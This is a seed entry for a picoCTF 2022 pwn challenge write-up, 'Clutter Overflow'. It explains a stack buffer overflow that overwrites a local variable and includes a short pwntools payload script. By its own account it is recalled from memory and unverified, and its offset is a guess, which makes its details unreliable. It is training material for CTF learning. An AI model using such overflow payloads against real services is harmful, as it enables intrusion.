---
challenge: "Clutter Overflow"
ctf: "picoCTF 2022"
year: 2022
category: pwn
difficulty: medium
points: 200
techniques: [stack-buffer-overflow]
tools: [gdb, pwntools]
tags: [binary-exploitation, stack, variable-overwrite]
source_url: "https://play.picoctf.org/practice"
license: "unknown"
scrape_date: "2026-12-09"
has_runnable_env: true
flag_format: "picoCTF{...}"
verified: false
status: seed
train_ok: true
---

> [!warning] Unverified (hand-converted from recall)
> Recalled from memory to seed the schema, not re-checked against the source. The flag, exact points, year, source URL, and license may be wrong. Verify before relying on this entry.

## Challenge description

A program prints the flag only if a `code` variable on the stack equals a
specific magic value (e.g. `0xdeadbeef`). Input overflows a buffer that sits
below `code`.

## Recon

Decompiler shows `long code = 0;` adjacent to the input buffer, and a check
`if (code == 0xdeadbeef)` that prints the flag.

## Key idea

Overflow the buffer just enough to overwrite `code` with the magic value — a
variable overwrite, not a return-address hijack. See [[stack-buffer-overflow]].

## Solution steps

1. Find the offset from the buffer start to `code`.
2. Send `padding + p64(0xdeadbeef)`.

## Solve script

```python
from pwn import *
off = 0x208          # (guess: find offset to `code`)
payload = b"A"*off + p64(0xdeadbeef)
io = remote("HOST", 1234)
io.sendline(payload)
print(io.recvall().decode())
```

## Flag

```
picoCTF{...}   # (unverified)
```

## Source

- Source: picoCTF practice
